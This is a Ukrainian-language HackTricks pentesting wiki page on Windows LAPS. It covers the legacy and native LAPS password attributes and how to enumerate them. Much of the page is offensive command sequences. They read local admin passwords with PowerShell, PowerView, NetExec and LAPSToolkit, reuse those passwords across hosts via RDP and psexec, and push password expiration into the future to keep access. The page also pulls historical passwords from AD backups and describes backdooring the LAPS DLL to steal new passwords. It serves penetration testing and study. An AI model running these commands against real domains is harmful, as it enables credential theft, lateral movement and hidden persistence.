# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

Наразі під час оцінювання можна зустріти **2 різновиди LAPS** :

- **Застарілий Microsoft LAPS**: зберігає пароль локального адміністратора в **`ms-Mcs-AdmPwd`** , а час завершення його дії — в **`ms-Mcs-AdmPwdExpirationTime`**.
- **Windows LAPS** (вбудований у Windows, починаючи з оновлень за квітень 2023 року): може й надалі емулювати застарілий режим, але в нативному режимі використовує атрибути **`msLAPS-*`** , підтримує **шифрування паролів**, **історію паролів**, і **резервне копіювання пароля DSRM** для контролерів домену.

LAPS призначений для керування **паролями локальних адміністраторів**, щоб вони були **унікальними, випадковими та часто змінювалися** на комп’ютерах, приєднаних до домену. Якщо ви можете читати ці атрибути, зазвичай можна **отримати доступ до відповідного вузла як локальний адміністратор** . У багатьох середовищах важливо не лише прочитати сам пароль, а й з’ясувати, **кому делегували доступ** до атрибутів пароля.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>Атрибути застарілого Microsoft LAPS

У разі використання застарілого Microsoft LAPS до об’єктів комп’ютерів у домені додаються два атрибути:<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**: **пароль адміністратора у відкритому тексті**
- **`ms-Mcs-AdmPwdExpirationTime`**: **час завершення дії пароля**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Атрибути Windows LAPS

Нативний Windows LAPS додає до об’єктів комп’ютерів кілька нових атрибутів:<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**: блок пароля у відкритому тексті, що зберігається у форматі JSON, якщо шифрування не ввімкнено
- **`msLAPS-PasswordExpirationTime`**: запланований час завершення дії пароля
- **`msLAPS-EncryptedPassword`**: зашифрований поточний пароль
- **`msLAPS-EncryptedPasswordHistory`**: зашифрована історія паролів
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**: зашифровані дані пароля DSRM для контролерів домену
- **`msLAPS-CurrentPasswordVersion`**: відстеження версій на основі GUID, яке використовує новіша логіка виявлення відкату (схема лісу Windows Server 2025)

Якщо атрибут **`msLAPS-Password`** доступний для читання, його значення — це об’єкт JSON із назвою облікового запису, часом оновлення та паролем у відкритому тексті, наприклад:<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>Перевірити, чи активовано

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>Доступ до пароля LAPS

Ви можете **завантажити необроблену політику LAPS** з `\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol` і використати **`Parse-PolFile`** з пакета [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser), щоб перетворити цей файл у зручний для читання формат.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>Командлети PowerShell для застарілого Microsoft LAPS

Якщо встановлено застарілий модуль LAPS, зазвичай доступні такі командлети:

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>Командлети PowerShell для Windows LAPS

Вбудований Windows LAPS постачається з новим модулем PowerShell і новими командлетами:

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

Тут важливо враховувати кілька операційних деталей:<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** автоматично обробляє **застарілий LAPS**, **Windows LAPS із відкритим текстом** і **зашифрований Windows LAPS**.
- Якщо пароль зашифровано й ви можете його **читати** , але не можете **розшифрувати** , командлет повертає метадані, як-от **`Source`**, **`DecryptionStatus`**, і **`AuthorizedDecryptor`** , навіть якщо не може повернути пароль у відкритому вигляді.
- У **зашифрованому Windows LAPS** **дозвіл на читання** і **дозвіл на розшифрування** — це **різні елементи керування**. Наявність дозволу на читання OU / об’єкта не означає автоматично, що ви можете розшифрувати **`msLAPS-EncryptedPassword`**.
- **Історія паролів** доступна лише тоді, коли ввімкнено **шифрування Windows LAPS** .
- На контролерах домену джерелом у результаті може бути **`EncryptedDSRMPassword`**.

Це корисно під час оцінювання безпеки, оскільки поле **`AuthorizedDecryptor`** вказує, **для якого користувача чи групи зашифровано цей блок даних**, часто перетворюючи невдале зчитування пароля на нову ціль для підвищення привілеїв.

### PowerView / LDAP

**PowerView** також можна використовувати, щоб з’ясувати, **хто може читати пароль і зчитувати його**:

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

Якщо **`msLAPS-Password`** доступний для читання, розберіть повернений JSON і витягніть **`p`** для пароля та **`n`** для імені керованого локального облікового запису адміністратора.

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

Це поле **`n`** важливе в новіших розгортаннях, оскільки **автоматичне керування обліковими записами Windows LAPS** може використовувати **власний обліковий запис** замість вбудованого **`Administrator`**, а в новіших системах **Windows 11 24H2 / Windows Server 2025** ім’я цього облікового запису можна навіть **рандомізувати** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / засоби віддаленого адміністрування

Сучасні засоби підтримують і застарілий Microsoft LAPS, і Windows LAPS.

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- Нові збірки **NetExec** підтримують **`ms-Mcs-AdmPwd`**, **`msLAPS-Password`** і **`msLAPS-EncryptedPassword`**.
- **`pyLAPS`** і далі корисний для роботи із **застарілим Microsoft LAPS** у Linux, але він працює лише з **`ms-Mcs-AdmPwd`**.
- Новіші кросплатформні інструменти, як-от **`LAPS4LINUX`**, інструменти на основі **`dpapi-ng`** і нові робочі процеси **NetExec** , також можуть працювати з **вбудованим Windows LAPS** із хостів під керуванням інших ОС.
- Якщо в середовищі використовується **зашифрований Windows LAPS**, простого читання LDAP недостатньо: потрібно також бути **авторизованим розшифровувачем** (або мати еквівалентні матеріали для розшифрування, наприклад офлайн-матеріали кореневого ключа DPAPI-NG домену).<sup>[[5]](#references)</sup>
- У **Windows 11 24H2 / Windows Server 2025** не слід вважати, що керований локальний адміністратор завжди має ім’я **`Administrator`**. Автоматичне керування обліковими записами може створити власний обліковий запис і, за бажанням, рандомізувати його ім’я, тому перед масштабним використанням **`--laps`** спершу визначте ім’я облікового запису за допомогою **`n`** / **`Account`** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>Зловживання правами синхронізації каталогу

Якщо ви маєте доменні права на **синхронізацію каталогу** , а не прямий доступ на читання кожного об’єкта комп’ютера, LAPS усе одно може бути цікавим.

Поєднання **`DS-Replication-Get-Changes`** із **`DS-Replication-Get-Changes-In-Filtered-Set`** або **`DS-Replication-Get-Changes-All`** можна використовувати для синхронізації атрибутів **конфіденційних / відфільтрованих для RODC** , таких як застарілий **`ms-Mcs-AdmPwd`**. BloodHound моделює це як **`SyncLAPSPassword`**. Докладніше про права реплікації див. у розділі [DCSync](dcsync.md).

## LAPSToolkit

[LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit) спрощує перерахування LAPS за допомогою кількох функцій.<sup>[[6]](#references)</sup>\
Одна з них — аналіз **`ExtendedRights`** для **усіх комп’ютерів із увімкненим LAPS.** Це показує, яким саме **групам** **делеговано право читати паролі LAPS**; часто це користувачі із захищених груп.\
**Обліковий запис** , який **приєднав комп’ютер** до домену, отримує право `All Extended Rights` для цього хоста, що дає цьому **обліковому запису** змогу **читати паролі**. Під час перерахування можна виявити обліковий запис користувача, який може прочитати пароль LAPS на хості. Це може допомогти нам **визначити цільових користувачів AD** , які можуть читати паролі LAPS.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>Вивантаження паролів LAPS за допомогою NetExec / CrackMapExec

Якщо у вас немає інтерактивної оболонки PowerShell, цим привілеєм можна скористатися віддалено через LDAP:

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

Це вивантажить усі секрети LAPS, доступні для читання користувачу, і дасть змогу переміщатися мережею з іншим паролем локального адміністратора.

## <span class="translation-source-anchor" id="using-laps-password"></span>Використання пароля LAPS

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>Закріплення доступу за допомогою LAPS

### <span class="translation-source-anchor" id="expiration-date"></span>Дата завершення терміну дії

Ставши адміністратором, можна **отримати паролі** й **не дозволити** комп’ютеру **оновити** свій **пароль** , **встановивши дату завершення терміну дії на майбутнє**.

Застарілий Microsoft LAPS:

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

Вбудований Windows LAPS натомість використовує **`msLAPS-PasswordExpirationTime`** :

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> Пароль усе одно зміниться, якщо **адміністратор** скористається **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`**, або якщо ввімкнено параметр **Не дозволяти, щоб термін дії пароля перевищував визначений політикою** .

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>Застереження щодо відкату знімків у новіших версіях Windows LAPS

Старі методи відкату знімків / образів **менш надійні** проти нових розгортань **Windows LAPS** . У **Windows 11 24H2 / Windows Server 2025**, якщо схема лісу містить **`msLAPS-CurrentPasswordVersion`** (**схема лісу Windows Server 2025**), клієнт порівнює локально кешований GUID зі значенням, збереженим в AD, і **негайно змінює пароль** , коли відкат створює **неузгоджений стан**.

На практиці це означає, що збереження доступу на основі знімків або спроби відновити старий відомий пароль локального адміністратора можуть швидко зірватися, а не тривати до наступного звичайного завершення терміну дії пароля.<sup>[[2]](#references)</sup>

Цей захист застосовується лише до **Windows LAPS, інтегрованого з AD** , і залежить від того, чи може повернута до попереднього стану машина **автентифікуватися в AD**. Якщо машина більше не може зв’язатися з AD, допомогти можуть **історія паролів** або **доступ до резервної копії AD** .

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>Застереження щодо втручання в автоматичне керування обліковим записом

Коли ввімкнено **автоматичне керування обліковим записом** , Windows LAPS керує життєвим циклом керованого локального облікового запису адміністратора. Неочікувані спроби перейменувати, переналаштувати або іншим чином змінити цей обліковий запис можуть бути відхилені з помилкою **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`**, тому методи збереження доступу, що залежать від непомітної зміни керованого облікового запису LAPS, менш надійні на новіших кінцевих пристроях.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>Відновлення історичних паролів із резервних копій AD

Якщо ввімкнено **шифрування Windows LAPS і історію паролів** , підключені резервні копії AD можуть стати додатковим джерелом секретів. Якщо ви маєте доступ до підключеного знімка AD і використовуєте **режим відновлення**, можна запитувати старіші збережені паролі, не звертаючись до активного контролера домену.<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

Це має значення переважно в разі **викрадення резервної копії AD**, **зловживання автономною криміналістикою** або **доступу до носіїв аварійного відновлення**.

### <span class="translation-source-anchor" id="backdoor"></span>Бекдор

Початковий вихідний код застарілого Microsoft LAPS можна знайти [тут](https://github.com/GreyCorbel/admpwd), тому в код можна вбудувати бекдор (наприклад, у метод `Get-AdmPwdPassword` у `Main/AdmPwd.PS/Main.cs`), який певним чином **викрадатиме нові паролі або зберігатиме їх деінде**.

Потім скомпілюйте новий `AdmPwd.PS.dll` і завантажте його на комп’ютер у `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll` (і змініть час модифікації).

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Вступ до Microsoft LAPS – рішення для паролів локальних адміністраторів](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Розширення схеми та прав Windows LAPS для Windows Server Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Початок роботи з Windows LAPS і Windows Server Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Режими керування обліковими записами Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [Внутрішня будова LAPS 2.0 — блог XPN Infosec](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit — leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
